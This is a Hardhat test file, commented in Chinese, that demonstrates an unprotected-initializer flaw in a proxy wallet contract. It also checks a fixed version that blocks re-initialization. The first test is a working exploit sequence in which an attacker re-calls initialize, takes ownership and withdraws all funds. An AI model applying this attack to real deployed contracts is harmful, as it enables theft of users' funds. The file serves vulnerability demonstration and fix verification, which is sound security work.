const { ethers } = require("hardhat");
const assert = require("assert");

describe("Unprotected Initializer PoC（未保护 initializer 抢 owner）", function () {
  it("漏洞版：攻击者重新初始化抢 owner 并抽干", async function () {
    const [owner, attacker] = await ethers.getSigners();

    const Wallet = await ethers.getContractFactory("Wallet");
    const impl = await Wallet.deploy();
    await impl.waitForDeployment();

    const Proxy = await ethers.getContractFactory("Proxy");
    const proxy = await Proxy.deploy(await impl.getAddress());
    await proxy.waitForDeployment();

    const wallet = await ethers.getContractAt("Wallet", await proxy.getAddress());

    await wallet.initialize(owner.address);
    console.log("[初始化] owner:", await wallet.owner());

    await owner.sendTransaction({ to: await proxy.getAddress(), value: ethers.parseEther("10") });

    await wallet.connect(attacker).initialize(attacker.address);
    console.log("[攻击后] owner:", await wallet.owner());

    await wallet.connect(attacker).withdraw();

    const proxyBal = await ethers.provider.getBalance(await proxy.getAddress());
    console.log("[攻击后] proxy 余额:", ethers.formatEther(proxyBal), "ETH (应 0)");

    assert.strictEqual(proxyBal.toString(), "0", "代理资金应被抽干");
    assert.strictEqual(await wallet.owner(), attacker.address, "owner 应被攻击者抢占");
    console.log("✓ 复现成功\n");
  });

  it("修复版：initializer 只能初始化一次，攻击者回滚", async function () {
    const [owner, attacker] = await ethers.getSigners();

    const WalletFixed = await ethers.getContractFactory("WalletFixed");
    const impl = await WalletFixed.deploy();
    await impl.waitForDeployment();

    const Proxy = await ethers.getContractFactory("Proxy");
    const proxy = await Proxy.deploy(await impl.getAddress());
    await proxy.waitForDeployment();

    const wallet = await ethers.getContractAt("WalletFixed", await proxy.getAddress());

    await wallet.initialize(owner.address);
    await owner.sendTransaction({ to: await proxy.getAddress(), value: ethers.parseEther("10") });

    let reverted = false;
    try {
      await wallet.connect(attacker).initialize(attacker.address);
    } catch (e) {
      reverted = true;
    }

    assert.strictEqual(reverted, true, "攻击者的 re-init 应回滚");
    assert.strictEqual(await wallet.owner(), owner.address, "owner 应仍是原 owner");
    const proxyBal = await ethers.provider.getBalance(await proxy.getAddress());
    assert.strictEqual(proxyBal.toString(), ethers.parseEther("10").toString(), "资金应安全");
    console.log("✓ 修复验证成功\n");
  });
});
